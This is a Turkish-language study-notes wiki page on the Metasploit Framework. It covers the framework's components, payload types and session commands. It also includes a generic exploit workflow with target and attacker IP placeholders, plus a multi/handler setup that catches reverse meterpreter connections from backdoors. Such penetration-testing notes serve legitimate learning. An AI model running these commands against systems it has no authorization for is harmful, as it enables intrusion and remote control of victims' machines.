---
baslik: "Metasploit Framework"
etiketler: [metasploit, msf, exploit, framework]
kategori: varlik
olusturulma: 2026-04-10
guncelleme: 2026-04-10
kaynak_sayisi: 5
ilgili_kaynaklar: [81 Meterpreter.txt, 85 Session Açmak.txt, 87 SSH.txt, 88 VNC.txt, 100 Ekran Görüntülerini Ele Geçirmek.txt]
---

# Metasploit Framework

Metasploit, Rapid7 tarafından geliştirilen dünyanın en yaygın kullanılan açık kaynaklı **penetrasyon testi framework'üdür**. [[kali-linux]]'te önceden yüklü gelir.

## Temel Bileşenler

| Bileşen | Açıklama |
|---------|----------|
| **MSF Console** | Ana etkileşimli arayüz (`msfconsole`) |
| [[msfvenom]] | Payload ve backdoor üretimi |
| [[meterpreter]] | Gelişmiş post-exploitation session'ı |
| **Auxiliary** | Tarama ve bilgi toplama modülleri |

## Kullanım Akışı

```
msfconsole                          # Arayüzü başlat
search <servis/zafiyet>             # Modül ara
use <modül_yolu>                    # Modülü seç
show options                        # Parametreleri göster
set RHOSTS <hedef_ip>               # Hedef IP
set LHOST <saldırgan_ip>            # Kendi IP
exploit                             # Saldırıyı başlat
```

## Payload Tipleri

- **Reverse TCP/HTTP/HTTPS:** Hedef → saldırgana bağlantı (tercih edilen)
- **Bind TCP:** Saldırgan → hedefe bağlantı (firewall riski)
- **Meterpreter:** En gelişmiş session türü
- **Shell:** Basit komut satırı

## Session Yönetimi

```
sessions -l           # Açık session'ları listele
sessions -i <id>      # Session'a gir
background            # Session'ı arka plana al
```

## Multi/Handler (Bağlantı Dinleme)

Backdoor'lardan gelen bağlantıları yakalamak için:
```
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST <ip>
set LPORT <port>
exploit -j -z
```

## İlgili Sayfalar

- [[msfvenom]]
- [[meterpreter]]
- [[metasploitable]]
- [[backdoor]]
- [[reverse-shell]]
- [[kali-linux]]
